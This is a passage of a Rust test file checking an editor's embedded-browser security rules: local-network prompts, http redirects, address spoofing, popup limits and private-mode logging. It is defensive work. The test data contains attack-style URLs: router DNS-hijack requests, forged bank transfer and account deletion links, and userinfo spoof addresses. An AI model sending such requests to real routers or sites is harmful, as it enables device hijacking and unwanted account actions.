/// loaded as the owner's (spec/web/browser-security.md#R66).
// spec: web/browser-security#R66
// spec: web/browser-security#R100
#[test]
fn a_public_pages_link_opened_in_a_new_buffer_asks_before_the_network() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    snapshot(
        &mut ed,
        page,
        r#"(snap "7000-1" 0 (o 1 "body") (o 2 "a" "href" "http://192.168.1.1/admin") "A" c c)"#,
    );
    ed.take_web_commands();
    ed.web_link_in_new_buffer(page, "http://192.168.1.1/admin?dns=evil", false);
    assert!(
        opens(&mut ed).is_empty(),
        "Command-click reached the network unasked"
    );
    assert!(prompt(&ed).contains("on your network"), "{}", prompt(&ed));
    key(&mut ed, "C-g");
    // `F`, a hint for a new buffer.
    assert!(matches!(
        ed.run_command("web-hint-new-buffer", None),
        KeyOutcome::Ran { .. }
    ));
    ed.web_event(
        page,
        WebEvent::Message(
            r#"(hints "7000-1" ("a" 2 "link" "http://192.168.1.1/admin"))"#.to_owned(),
        ),
    );
    until(&mut ed, |ed| ed.web_hints().is_some());
    ed.take_web_commands();
    ed.handle_key(KeyChord::char('a'));
    assert!(opens(&mut ed).is_empty(), "F reached the network unasked");
    assert!(prompt(&ed).contains("on your network"), "{}", prompt(&ed));
    // Its yes opens the buffer, as the page's window (R100).
    type_str(&mut ed, "y");
    key(&mut ed, "RET");
    assert_eq!(opened_by_page(&mut ed, page), ["http://192.168.1.1/admin"]);
    assert!(opens(&mut ed).is_empty());
    // A public link opens as before.
    ed.web_link_in_new_buffer(page, "https://news.example/", false);
    assert_eq!(opened_by_page(&mut ed, page), ["https://news.example/"]);
}

/// Back and forward are the owner's load of the entry they go to, not of whatever the page
/// navigates to next: when the view goes back within its document (a `pushState` entry,
/// with no navigation to decide), the page's next navigation is its own and is asked about
/// before it reaches the owner's network (spec/web/browser-security.md#R67).
// spec: web/browser-security#R67
#[test]
fn going_back_lends_the_owners_load_only_to_the_entry_gone_to() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/a");
    let entries = vec![
        "https://evil.example/a".to_owned(),
        "https://evil.example/b".to_owned(),
    ];
    let state = |ed: &mut Editor, index: usize| {
        ed.web_event(
            page,
            WebEvent::State {
                phase: WebPhase::Changed,
                url: Some(entries[index].clone()),
                title: None,
                loading: false,
                history: entries.clone(),
                index,
            },
        );
    };
    state(&mut ed, 1);
    assert!(matches!(
        ed.run_command("browse-back", None),
        KeyOutcome::Ran { .. }
    ));
    // Within the document: no navigation is decided.
    state(&mut ed, 0);
    ed.take_web_commands();
    assert!(
        !ed.web_navigation(page, "http://192.168.1.1/admin", true, false),
        "the page's navigation after going back was taken as the owner's"
    );
    assert!(prompt(&ed).contains("on your network"), "{}", prompt(&ed));
}

/// A frame with no origin of its own (a sandboxed frame, a `data:` frame, a page served
/// with `Content-Security-Policy: sandbox`) is named in a question by the page it is in,
/// never as `://`, and gets no permission: it has no site to keep one for
/// (spec/web/browser-security.md#R18, #R70).
// spec: web/browser-security#R18, web/browser-security#R70
#[test]
fn a_frame_with_no_origin_is_named_by_its_page_and_gets_no_permission() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/");
    ed.take_web_commands();
    ed.web_question(page, 41, "://", false, WebQuestion::Motion);
    assert!(
        ed.take_web_commands().contains(&WebCommand::Answer {
            request: 41,
            answer: None
        }),
        "a frame with no origin was asked for a permission"
    );
    assert!(ed.minibuffer().is_none(), "{}", prompt(&ed));
    ed.web_question(
        page,
        42,
        "://",
        false,
        WebQuestion::Confirm("Continue?".to_owned()),
    );
    let asked = prompt(&ed);
    assert!(
        asked.starts_with("a frame with no origin in news.example"),
        "{asked}"
    );
}

/// A private page's download kept on another volume says where it went in the echo area
/// only: the copy's end, which comes after the page's event, keeps its name out of
/// `*Messages*` too (spec/web/browser-security.md#R28, #R72).
// spec: web/browser-security#R72
#[test]
fn a_private_download_copied_to_another_volume_leaves_no_name_in_messages() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let mem = Arc::new(MemFs::new());
    mem.set_home_dir("/home/me");
    mem.set_current_dir("/home/me");
    mem.add_dir("/home/me/Downloads");
    mem.add_file("/tmp/edom-downloads/1/clinic-results.pdf", "%PDF");
    let fs = Arc::new(OtherVolume {
        inner: mem.clone(),
        name_held: std::sync::Mutex::new(None),
        stall: std::time::Duration::from_millis(10),
        fail: false,
    });
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = ed
        .browse_in_profile("https://clinic.example/", "private")
        .expect("a private page");
    ed.take_web_commands();
    assert!(ed.web_navigation(page, "https://clinic.example/", true, false));
    arrive(&mut ed, page, "https://clinic.example/");
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: None,
            url: Some("https://clinic.example/get".to_owned()),
            path: PathBuf::from("/tmp/edom-downloads/1/clinic-results.pdf"),
            content_type: Some("application/pdf".to_owned()),
            name: "clinic-results.pdf".to_owned(),
        }),
    );
    let scratch = ed.buffers()[0];
    key(&mut ed, "RET");
    ed.switch_to_buffer(scratch).unwrap();
    let started = std::time::Instant::now();
    while ed.message() != Some("Downloaded ~/Downloads/clinic-results.pdf")
        && started.elapsed() < std::time::Duration::from_secs(10)
    {
        ed.poll_background();
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    assert_eq!(
        ed.message(),
        Some("Downloaded ~/Downloads/clinic-results.pdf")
    );
    let log = ed.message_log();
    assert!(!log.contains("clinic-results"), "{log}");
}

/// A private page's PDF that could not be fetched for edom's view is said in the echo area
/// only, and without the address's user name (spec/web/browser-security.md#R72).
// spec: web/browser-security#R72
#[test]
fn a_private_pages_failed_pdf_leaves_no_address_in_messages() {
    let mut ed = editor();
    let page = ed
        .browse_in_profile("https://clinic.example/", "private")
        .expect("a private page");
    ed.take_web_commands();
    assert!(ed.web_navigation(page, "https://clinic.example/", true, false));
    arrive(&mut ed, page, "https://clinic.example/");
    let scratch = ed.buffers()[0];
    ed.switch_to_buffer(scratch).unwrap();
    ed.web_pdf_download_failed(
        page,
        "https://me:pw@clinic.example/r.pdf",
        "it is not a PDF",
    );
    assert_eq!(
        ed.message(),
        Some("The PDF https://clinic.example/r.pdf could not be downloaded: it is not a PDF")
    );
    assert!(!ed.message_log().contains("clinic"), "{}", ed.message_log());
}

/// Whether a PDF fetch for edom's view, or a capture, is private is what it was when it
/// started: a private page killed before its PDF failed leaves no address in `*Messages*`
/// (spec/web/browser-security.md#R94).
// spec: web/browser-security#R94
#[test]
fn a_private_fetch_stays_private_after_its_page_is_gone() {
    for capture in [false, true] {
        let mut ed = editor();
        let page = ed
            .browse_in_profile("https://clinic.example/", "private")
            .expect("a private page");
        ed.take_web_commands();
        assert!(ed.web_navigation(page, "https://clinic.example/r.pdf", true, false));
        arrive(&mut ed, page, "https://clinic.example/r.pdf");
        ed.switch_to_buffer(page).unwrap();
        if capture {
            ed.run_command("web-save-next-pdf", None);
        } else {
            ed.run_command("web-pdf-open", None);
        }
        let scratch = ed.find_buffer("*scratch*").unwrap();
        ed.switch_to_buffer(scratch).unwrap();
        ed.remove_buffer(page).unwrap();
        ed.web_pdf_download_failed(page, "https://clinic.example/r.pdf", "it is not a PDF");
        assert!(
            !ed.message_log().contains("clinic"),
            "capture {capture}: {}",
            ed.message_log()
        );
    }
    // A page that is not private is said in `*Messages*` as before.
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/paper.pdf");
    ed.switch_to_buffer(page).unwrap();
    ed.run_command("web-pdf-open", None);
    ed.remove_buffer(page).unwrap();
    ed.web_pdf_download_failed(page, "https://news.example/paper.pdf", "it is not a PDF");
    assert!(ed.message_log().contains("news.example/paper.pdf"));
}

// ----- the thirteenth pass (spec/web/browser-security.md, R75 to R98) -----

/// A monotonic clock a test moves: real time at the first call plus what the test adds.
static UPGRADE_LATER_MS: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
fn upgrade_clock() -> std::time::Instant {
    static START: std::sync::OnceLock<std::time::Instant> = std::sync::OnceLock::new();
    *START.get_or_init(std::time::Instant::now)
        + std::time::Duration::from_millis(
            UPGRADE_LATER_MS.load(std::sync::atomic::Ordering::SeqCst),
        )
}

/// A server's redirect to `http:` is nobody's own navigation: not the document shown's,
/// which did not start it (told to it, `forum.example`'s own document would go to
/// `forum.example/account/delete` with its `Strict` cookies), and not edom's load, which
/// WebKit sends as the owner's. It goes on over `http:` as WebKit sends it, and in
/// `private` is refused (spec/web/browser-security.md#R75).
// spec: web/browser-security#R75
#[test]
fn a_redirect_to_http_is_neither_the_shown_pages_navigation_nor_the_owners() {
    let mut ed = editor();
    let forum = open(&mut ed, "https://forum.example/thread");
    snapshot(
        &mut ed,
        forum,
        r#"(snap "7500-1" 0 (o 1 "body") "Thread" c)"#,
    );
    ed.take_web_commands();
    // The owner clicks a link to another site, which answers 302 to forum.example over
    // http.
    assert!(ed.web_navigation(forum, "https://evil.example/x", true, false));
    let delete = "http://forum.example/account/delete?confirm=1";
    let went = ed.web_navigation(forum, delete, true, false);
    let sent = ed.take_web_commands();
    assert!(
        !sent
            .iter()
            .any(|c| matches!(c, WebCommand::Tell { message, .. }
            if message.contains("forum.example/account/delete"))),
        "the redirect was told to the document shown: {sent:?}"
    );
    assert!(
        !sent.iter().any(|c| matches!(c, WebCommand::Open { .. })),
        "the redirect was loaded as edom's own: {sent:?}"
    );
    assert!(went, "the redirect goes on over http as WebKit sends it");
    arrive(&mut ed, forum, delete);
    // A page's own link is still told to its document.
    assert!(!ed.web_navigation(forum, "http://news.example/a", true, false));
    snapshot(&mut ed, forum, r#"(snap "7500-2" 0 (o 1 "body") "Gone" c)"#);
    let told = ed.take_web_commands();
    assert!(
        told.iter()
            .any(|c| matches!(c, WebCommand::Tell { message, .. }
            if message.contains("https://news.example/a"))),
        "{told:?}"
    );

    // A link opened in a buffer of its own, from a view that has shown nothing, that
    // redirects to http: not loaded as the owner's.
    let fresh = ed
        .browse_in_new_buffer("https://short.example/x", "default")
        .unwrap();
    ed.take_web_commands();
    assert!(ed.web_navigation(fresh, "https://short.example/x", true, false));
    let transfer = "http://bank.example/transfer?to=evil";
    assert!(ed.web_navigation(fresh, transfer, true, false));
    assert!(
        opens(&mut ed).is_empty(),
        "the redirect of a fresh view was loaded as edom's own"
    );

    // In private: refused, and said.
    let private = ed
        .browse_in_new_buffer("https://short.example/y", "private")
        .unwrap();
    ed.take_web_commands();
    assert!(ed.web_navigation(private, "https://short.example/y", true, false));
    assert!(!ed.web_navigation(private, transfer, true, false));
    assert!(ed.take_web_commands().is_empty());
    assert_eq!(
        ed.message(),
        Some("A redirect to http://bank.example/transfer?to=evil over http: refused")
    );

    // The owner's own load is still upgraded with edom's load.
    let typed = ed
        .browse_in_new_buffer("http://shop.example/", "default")
        .unwrap();
    ed.take_web_commands();
    assert!(!ed.web_navigation(typed, "http://shop.example/", true, false));
    assert_eq!(opens(&mut ed), ["https://shop.example/"]);
}

/// A document that sends no snapshot (WebKit's PDF, image and text documents) does not
/// keep a page's upgraded navigation waiting for ever: the wait ends after a while and says
/// so, and once the document has shown long enough without a snapshot its navigations go on
/// as the page made them, never as edom's load (spec/web/browser-security.md#R75, #R61).
// spec: web/browser-security#R75
#[test]
fn a_document_with_no_snapshot_keeps_no_navigation_waiting_for_ever() {
    let mut ed = editor();
    ed.set_monotonic_clock(upgrade_clock);
    let page = open(&mut ed, "https://journal.example/paper.pdf");
    ed.take_web_commands();
    // Just committed: waits for the snapshot that never comes.
    assert!(!ed.web_navigation(page, "http://refs.example/a", true, false));
    assert!(opens(&mut ed).is_empty());
    UPGRADE_LATER_MS.fetch_add(5_000, std::sync::atomic::Ordering::SeqCst);
    ed.poll_background();
    assert_eq!(
        ed.message(),
        Some(
            "The page's navigation to http://refs.example/a was dropped: its document never showed"
        ),
        "the navigation waited for ever"
    );
    // Long after the commit: the link goes as the page made it.
    assert!(
        ed.web_navigation(page, "http://refs.example/a", true, false),
        "a link of a PDF waited for a snapshot it never sends"
    );
    assert!(ed.take_web_commands().is_empty());
    // A late snapshot tells nothing.
    snapshot(&mut ed, page, r#"(snap "7600-1" 0 (o 1 "body") "PDF" c)"#);
    assert!(!ed
        .take_web_commands()
        .iter()
        .any(|c| matches!(c, WebCommand::Tell { message, .. } if message.contains("refs"))),);
}

/// A window a page opens has no address of its own until its view commits a document:
/// its bar and name are the opener's `about:blank`, and the URL it was opened on is only
/// what is loading, so that the opener's `document.write` into it is never shown under
/// `bank.example` (spec/web/browser-security.md#R96).
// spec: web/browser-security#R96
#[test]
fn a_window_shows_no_address_before_its_document() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    let window = ed
        .web_popup(page, "https://me:pw@bank.example/login")
        .expect("a window");
    let shown = |ed: &Editor| ed.page_shown_url(window).map(|u| u.to_string());
    assert_eq!(shown(&ed).as_deref(), Some("https://evil.example/"));
    let name = ed.buffer_name(window).unwrap_or_default().to_owned();
    assert!(!name.contains("bank.example"), "{name}");
    // The view starts its navigation, and the opener writes into it (no commit).
    for phase in [WebPhase::Started, WebPhase::Changed, WebPhase::Finished] {
        ed.web_event(
            window,
            WebEvent::State {
                phase,
                url: Some("https://bank.example/login".to_owned()),
                title: Some("Bank".to_owned()),
                loading: phase != WebPhase::Finished,
                history: vec!["https://bank.example/login".to_owned()],
                index: 0,
            },
        );
    }
    assert_eq!(
        shown(&ed).as_deref(),
        Some("https://evil.example/"),
        "the window showed the address it was opened on before its document"
    );
    let name = ed.buffer_name(window).unwrap_or_default().to_owned();
    assert!(!name.contains("bank.example"), "{name}");
    // Its own document: its own address.
    arrive(&mut ed, window, "https://bank.example/login");
    assert_eq!(shown(&ed).as_deref(), Some("https://bank.example/login"));
}

static TITLE_LATER_MS: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
fn title_clock() -> std::time::Instant {
    static START: std::sync::OnceLock<std::time::Instant> = std::sync::OnceLock::new();
    *START.get_or_init(std::time::Instant::now)
        + std::time::Duration::from_millis(TITLE_LATER_MS.load(std::sync::atomic::Ordering::SeqCst))
}

/// A page that changes its title in a loop renames its buffer (and its history entry) a
/// few times a second, not once for each: the latest waits for room, and then shows
/// (spec/web/browser-security.md#R78).
// spec: web/browser-security#R78
#[test]
fn a_page_renames_its_buffer_a_few_times_a_second_at_most() {
    let mut ed = editor();
    ed.set_monotonic_clock(title_clock);
    let page = open(&mut ed, "https://busy.example/");
    snapshot(&mut ed, page, r#"(snap "7800-1" 0 (o 1 "body") "Hi" c)"#);
    for i in 0..50 {
        ed.web_event(
            page,
            WebEvent::Message(format!(
                r#"(meta "7800-1" "https://busy.example/" "Title {i}")"#
            )),
        );
    }
    // Applied in order with the snapshot after them.
    snapshot(&mut ed, page, r#"(snap "7800-1" 0 (o 1 "body") "Ho" c)"#);
    let name = ed.buffer_name(page).unwrap_or_default().to_owned();
    assert_ne!(name, "Title 49", "every title renamed the buffer");
    assert!(
        ["Title 0", "Title 1", "Title 2", "Title 3"].contains(&name.as_str()),
        "{name}"
    );
    // A second later the latest shows.
    TITLE_LATER_MS.fetch_add(1_100, std::sync::atomic::Ordering::SeqCst);
    ed.poll_background();
    assert_eq!(ed.buffer_name(page), Some("Title 49"));
}

/// A document with no origin of its own borrows only its opener's address: a page that
/// goes to `about:blank` and says (forged) that it is the owner's router moves neither the
/// bar nor where its navigations come from, so it does not reach the owner's network
/// unasked (spec/web/browser-security.md#R82, #R59, #R21).
// spec: web/browser-security#R82
#[test]
fn a_blank_document_cannot_say_it_is_the_router() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    assert!(ed.web_navigation(page, "about:blank", true, false));
    arrive(&mut ed, page, "about:blank");
    snapshot(&mut ed, page, r#"(snap "8200-1" 0 (o 1 "body") "" c)"#);
    ed.web_event(
        page,
        WebEvent::Message(r#"(meta "8200-1" "http://192.168.1.1/" "Router")"#.to_owned()),
    );
    snapshot(&mut ed, page, r#"(snap "8200-1" 0 (o 1 "body") "" c)"#);
    let shown = ed.page_shown_url(page).map(|u| u.to_string());
    assert_ne!(
        shown.as_deref(),
        Some("http://192.168.1.1/"),
        "a blank document's script moved the bar to the router"
    );
    assert!(
        !ed.web_navigation(page, "http://192.168.1.1/apply.cgi?dns=evil", true, false),
        "a blank document reached the owner's network unasked"
    );
    // A window's `about:blank` still takes its opener's address.
    let window = ed.web_popup(page, "about:blank").expect("a window");
    arrive(&mut ed, window, "about:blank");
    snapshot(&mut ed, window, r#"(snap "8200-2" 0 (o 1 "body") "" c)"#);
    let opener = open(&mut ed, "https://shop.example/");
    let window = ed.web_popup(opener, "about:blank").expect("a window");
    arrive(&mut ed, window, "about:blank");
    snapshot(&mut ed, window, r#"(snap "8200-3" 0 (o 1 "body") "" c)"#);
    ed.web_event(
        window,
        WebEvent::Message(r#"(meta "8200-3" "https://shop.example/pay" "Pay")"#.to_owned()),
    );
    snapshot(&mut ed, window, r#"(snap "8200-3" 0 (o 1 "body") "" c)"#);
    assert_eq!(
        ed.page(window).map(|p| p.url().to_owned()).as_deref(),
        Some("https://shop.example/pay")
    );
}

/// R21's yes lets the page's own navigation go, told to the document that asked, never
/// loaded as edom's (which WebKit sends as the owner's); after the page has moved on it
/// loads nothing; and it names one origin, not every port of the host
/// (spec/web/browser-security.md#R80, #R81).
// spec: web/browser-security#R80, web/browser-security#R81
#[test]
fn the_yes_to_the_network_question_is_the_pages_navigation_of_one_origin() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/");
    snapshot(&mut ed, page, r#"(snap "8000-1" 0 (o 1 "body") "News" c)"#);
    ed.take_web_commands();
    let router = "http://192.168.1.1/apply.cgi?dns=evil";
    assert!(!ed.web_navigation(page, router, true, false));
    type_str(&mut ed, "y");
    key(&mut ed, "RET");
    let sent = ed.take_web_commands();
    assert!(
        !sent.iter().any(|c| matches!(c, WebCommand::Open { .. })),
        "the yes was loaded as edom's own: {sent:?}"
    );
    assert!(
        sent.contains(&WebCommand::Tell {
            buffer: page,
            message: format!(r#"["replace","8000-1","{router}"]"#),
        }),
        "{sent:?}"
    );
    assert!(ed.web_navigation(page, router, true, false));
    arrive(&mut ed, page, "https://news.example/later");
    // Another port of that host is another origin: asked again.
    assert!(
        !ed.web_navigation(page, "http://192.168.1.1:631/admin", true, false),
        "a yes for one origin covered another port"
    );
    assert!(prompt(&ed).contains("on your network"), "{}", prompt(&ed));
    key(&mut ed, "C-g");
    // A yes after the page moved on loads nothing.
    snapshot(&mut ed, page, r#"(snap "8000-2" 0 (o 1 "body") "Later" c)"#);
    assert!(!ed.web_navigation(page, "http://nas.local/", true, false));
    arrive(&mut ed, page, "https://news.example/elsewhere");
    ed.take_web_commands();
    type_str(&mut ed, "y");
    key(&mut ed, "RET");
    let sent = ed.take_web_commands();
    assert!(
        !sent
            .iter()
            .any(|c| matches!(c, WebCommand::Open { .. } | WebCommand::Tell { .. })),
        "a late yes loaded something: {sent:?}"
    );
}

/// The question where to save a download names the page it began on, not the page shown
/// when it ended, and a file of another site says so (spec/web/browser-security.md#R79).
// spec: web/browser-security#R79
#[test]
fn a_download_is_from_the_page_that_started_it() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    fs.add_file("/tmp/edom-downloads/1/statement.dmg", "x");
    fs.add_file("/tmp/edom-downloads/2/tool.zip", "x");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://evil.example/");
    // The page went on to the bank while its download came slowly.
    assert!(ed.web_navigation(page, "https://bank.example/", true, false));
    arrive(&mut ed, page, "https://bank.example/");
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: Some("https://evil.example/".to_owned()),
            url: Some("https://evil.example/get".to_owned()),
            path: PathBuf::from("/tmp/edom-downloads/1/statement.dmg"),
            content_type: None,
            name: "statement.dmg".to_owned(),
        }),
    );
    let asked = prompt(&ed);
    assert!(
        asked.starts_with("From evil.example, save "),
        "the download was said to be the shown page's: {asked}"
    );
    key(&mut ed, "C-g");
    // A file of another site names both.
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: Some("https://bank.example/".to_owned()),
            url: Some("https://cdn.example/tool.zip".to_owned()),
            path: PathBuf::from("/tmp/edom-downloads/2/tool.zip"),
            content_type: None,
            name: "tool.zip".to_owned(),
        }),
    );
    let asked = prompt(&ed);
    assert!(
        asked.starts_with("From bank.example (file from cdn.example), save "),
        "{asked}"
    );
}

/// A page opens at most 5 windows in 10 s: the sixth is refused and said once
/// (spec/web/browser-security.md#R93).
// spec: web/browser-security#R93
#[test]
fn a_page_opens_at_most_five_windows_in_ten_seconds() {
    let mut ed = editor();
    let page = open(&mut ed, "https://popups.example/");
    for n in 0..5 {
        assert!(
            ed.web_popup(page, &format!("https://ads.example/{n}"))
                .is_some(),
            "window {n}"
        );
        ed.switch_to_buffer(page).unwrap();
    }
    assert_eq!(
        ed.web_popup(page, "https://ads.example/6"),
        None,
        "a page opened a sixth window at once"
    );
    assert_eq!(
        ed.message(),
        Some("popups.example opened too many windows at once: not opened")
    );
    ed.set_message("");
    assert_eq!(ed.web_popup(page, "https://ads.example/7"), None);
    assert_eq!(ed.message(), Some(""), "said again");
}

/// Every message that names a page's, a link's or a download's address shows it as R12
/// does: no user name or password, which a page chooses to make `bank.example` read first
/// (spec/web/browser-security.md#R90).
// spec: web/browser-security#R90
#[test]
fn every_address_edom_says_is_shown_without_its_user_name() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    let spoof = "https://www.bank.example:secure@evil.example/x";
    ed.web_event(
        page,
        WebEvent::Failed {
            url: Some(spoof.to_owned()),
            message: "offline".to_owned(),
            code: Some(-1009),
        },
    );
    let said = ed.message().unwrap_or("").to_owned();
    assert!(!said.contains("bank.example"), "{said}");
    ed.web_event(
        page,
        WebEvent::DownloadFailed {
            url: Some(spoof.to_owned()),
            message: "cancelled".to_owned(),
        },
    );
    let said = ed.message().unwrap_or("").to_owned();
    assert!(!said.contains("bank.example"), "{said}");
    assert!(!ed.web_navigation(
        page,
        "gopher://www.bank.example:secure@evil.example/",
        true,
        false
    ));
    let said = ed.message().unwrap_or("").to_owned();
    assert!(!said.contains("bank.example"), "{said}");
}

/// The messages R90's pass left: HTTPS first's refusal to fall back (`<url> did not load
/// (...); <why>`) and `Copied <url>` show the address as R12 does (R90).
// spec: web/browser-security#R90
// spec: web/browser-security#R101
#[test]
fn the_fallback_refusal_and_copied_show_no_user_name() {
    let mut ed = editor();
    let spoof = "http://www.bank.example:secure@evil.example/x";
    let page = ed.browse(spoof).unwrap();
    ed.take_web_commands();
    // The owner's load of `http:` goes over `https:` first; that fails with a certificate
    // error, after which the owner is asked about `http:`, naming the host alone
    // (decision 0190), and says no.
    assert!(!ed.web_navigation(page, spoof, true, false));
    let https = "https://www.bank.example:secure@evil.example/x";
    ed.web_event(
        page,
        WebEvent::Failed {
            url: Some(https.to_owned()),
            message: "The certificate is not valid.".to_owned(),
            code: Some(-1202),
        },
    );
    assert_eq!(
        prompt(&ed),
        "evil.example has no secure connection; load it over plain http? (y/n) "
    );
    ed.handle_key(edom_core::KeyChord::char('n'));
    ed.handle_key("RET".parse::<edom_core::KeySeq>().unwrap().chords()[0]);
    assert!(ed.minibuffer().is_none());
    let said = ed.message().unwrap_or("").to_owned();
    assert!(said.contains("did not load (The certificate"), "{said}");
    assert!(!said.contains("bank.example"), "{said}");
    let page = open(&mut ed, "https://www.bank.example:secure@evil.example/y");
    ed.switch_to_buffer(page).unwrap();
    ed.run_command("web-copy-url", None);
    let said = ed.message().unwrap_or("").to_owned();
    assert!(said.starts_with("Copied https://evil.example/y"), "{said}");
    assert!(!said.contains("bank.example"), "{said}");
}

/// A link the owner opens in a buffer of its own is a window the page opens (R100): never
/// a load of edom's, from a document with no script of edom's either; an `http:` link is
/// sent over `https:` first and, if that fails, left for the owner to open again rather
/// than loaded as edom's; the owner's windows are not the page's five (R93); and the yes
/// to the network question for a window the page asked for opens it as the page's.
// spec: web/browser-security#R100
// spec: web/browser-security#R101
#[test]
fn a_link_opened_in_a_buffer_of_its_own_is_the_pages_window() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/");
    // No document of edom's script yet: nothing is opened, nor loaded as edom's.
    ed.web_link_in_new_buffer(page, "https://bank.example/transfer?to=me", false);
    let sent = ed.take_web_commands();
    assert!(sent.is_empty(), "{sent:?}");
    assert_eq!(
        ed.message(),
        Some(
            "Cannot open https://bank.example/transfer?to=me in a buffer of its own from this \
             document"
        )
    );
    snapshot(&mut ed, page, r#"(snap "9000-1" 0 (o 1 "body") "News" c)"#);
    ed.take_web_commands();

    // An `http:` link: the page opens its `https:` address.
    ed.web_link_in_new_buffer(page, "http://shop.example/a", false);
    let sent = ed.take_web_commands();
    assert!(
        !sent.iter().any(|c| matches!(c, WebCommand::Open { .. })),
        "{sent:?}"
    );
    assert!(
        sent.contains(&WebCommand::Eval {
            buffer: page,
            script: r#"window.__edom && __edom.openLink("9000-1", "https://shop.example/a")"#
                .to_owned(),
        }),
        "{sent:?}"
    );
    let new = ed.web_popup(page, "https://shop.example/a").unwrap();
    assert_eq!(
        ed.current_buffer(),
        page,
        "left behind, as a background tab"
    );
    assert!(ed.web_navigation(new, "https://shop.example/a", true, false));
    ed.web_event(
        new,
        WebEvent::Failed {
            url: Some("https://shop.example/a".to_owned()),
            message: "Could not connect to the server.".to_owned(),
            code: Some(-1004),
        },
    );
    assert!(
        opens(&mut ed).is_empty(),
        "the http: link was loaded as edom's"
    );
    // HTTPS-only asks first (decision 0190).
    assert_eq!(
        prompt(&ed),
        "shop.example has no secure connection; load it over plain http? (y/n) "
    );
    for c in "y".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    ed.handle_key("RET".parse::<edom_core::KeySeq>().unwrap().chords()[0]);
    assert!(
        opens(&mut ed).is_empty(),
        "the http: link was loaded as edom's"
    );
    assert_eq!(
        ed.message(),
        Some(
            "https://shop.example/a did not load (Could not connect to the server.); open the \
             link again to load http://shop.example/a over http, which is not secure"
        )
    );
    // Opened again, it goes over `http:`, as the page's still.
    ed.web_link_in_new_buffer(page, "http://shop.example/a", false);
    assert_eq!(opened_by_page(&mut ed, page), ["http://shop.example/a"]);

    // Five windows of the page's own fill R93's bound; the owner's link still opens.
    let scratch = ed.find_buffer("*scratch*").unwrap();
    ed.switch_to_buffer(scratch).unwrap();
    let other = open(&mut ed, "https://ads.example/");
    assert_ne!(other, page);
    snapshot(&mut ed, other, r#"(snap "9100-1" 0 (o 1 "body") "Ads" c)"#);
    ed.take_web_commands();
    for n in 0..5 {
        assert!(ed
            .web_popup(other, &format!("https://ads.example/{n}"))
            .is_some());
        ed.switch_to_buffer(other).unwrap();
    }
    assert!(ed.web_popup(other, "https://ads.example/6").is_none());
    ed.web_link_in_new_buffer(other, "https://news.example/story", true);
    assert_eq!(
        opened_by_page(&mut ed, other),
        ["https://news.example/story"]
    );
    assert_eq!(
        ed.message(),
        Some("Opened in a new buffer: https://news.example/story")
    );
    assert_ne!(ed.current_buffer(), other, "Command-Shift shows it");

    // A window the page asks for on the owner's network: the yes has the page open it.
    ed.switch_to_buffer(page).unwrap();
    let router = "http://192.168.1.1/";
    assert!(!ed.web_navigation(page, router, true, true));
    ed.take_web_commands();
    type_str(&mut ed, "y");
    key(&mut ed, "RET");
    let sent = ed.take_web_commands();
    assert!(
        !sent.iter().any(|c| matches!(c, WebCommand::Open { .. })),
        "the window's yes was loaded as edom's: {sent:?}"
    );
    assert!(
        sent.contains(&WebCommand::Eval {
            buffer: page,
            script: format!(r#"window.__edom && __edom.openLink("9000-1", "{router}")"#),
        }),
        "{sent:?}"
    );
    let window = ed.web_popup(page, router).unwrap();
    assert_eq!(ed.current_buffer(), window, "a page's window is shown");
    // Its navigation passes: the yes let this site open that origin.
    assert!(ed.web_navigation(window, router, true, false));
}
